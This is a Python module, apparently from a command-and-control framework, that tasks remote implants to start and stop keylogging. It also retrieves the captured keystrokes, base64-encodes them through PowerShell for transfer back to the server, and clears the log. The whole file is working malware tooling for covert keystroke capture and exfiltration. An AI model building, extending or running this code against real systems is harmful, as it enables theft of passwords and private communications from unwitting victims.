"""
Keylogger — Keyboard logging module
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class Keylogger:
    """
    Keylogger module
    
    Methods:
    - Start keylogger
    - Stop keylogger
    - Get logs
    - Clear logs
    - Windows: SetWindowsHookEx
    - Linux: X11 / /dev/input
    - macOS: CGEventTap
    """
    
    @staticmethod
    def start(implant_id: str, platform: str = "windows") -> Optional[int]:
        """
        Start keylogger on implant
        
        Args:
            implant_id: Beacon ID
            platform: Target platform
            
        Returns:
            Task ID or None
        """
        if platform == "windows":
            return manager.add_task(implant_id, "keylogger_start.exe")
        elif platform == "linux":
            return manager.add_task(implant_id, "keylogger_start")
        elif platform == "macos":
            return manager.add_task(implant_id, "keylogger_start")
        else:
            return manager.add_task(implant_id, "keylogger_start")
    
    @staticmethod
    def stop(implant_id: str) -> Optional[int]:
        """
        Stop keylogger on implant
        
        Args:
            implant_id: Beacon ID
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, "keylogger_stop")
    
    @staticmethod
    def get_logs(implant_id: str, file_path: str = "keylog.txt") -> Optional[int]:
        """
        Get keylogger logs
        
        Args:
            implant_id: Beacon ID
            file_path: Log file path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"type {file_path}")
    
    @staticmethod
    def get_logs_base64(implant_id: str, file_path: str = "keylog.txt") -> Optional[int]:
        """
        Get keylogger logs as base64
        
        Args:
            implant_id: Beacon ID
            file_path: Log file path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "[Convert]::ToBase64String([IO.File]::ReadAllBytes(\'{file_path}\'))"'
        )
    
    @staticmethod
    def clear_logs(implant_id: str, file_path: str = "keylog.txt") -> Optional[int]:
        """
        Clear keylogger logs
        
        Args:
            implant_id: Beacon ID
            file_path: Log file path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"echo > {file_path}")
    
    @staticmethod
    def start_and_monitor(implant_id: str, duration: int = 30) -> Dict[str, Any]:
        """
        Start keylogger, wait, stop, and get logs
        
        Args:
            implant_id: Beacon ID
            duration: Duration to run in seconds
            
        Returns:
            Status dictionary with logs
        """
        results = {}
        
        # Start
        results["start"] = Keylogger.start(implant_id)
        time.sleep(duration)
        
        # Stop
        results["stop"] = Keylogger.stop(implant_id)
        time.sleep(1)
        
        # Get logs
        results["logs"] = Keylogger.get_logs(implant_id)
        time.sleep(2)
        
        # Parse result
        if results["logs"]:
            result = db.query("SELECT result FROM tasks WHERE id=?", (results["logs"],))
            if result and result[0][0]:
                results["content"] = result[0][0]
        
        return results
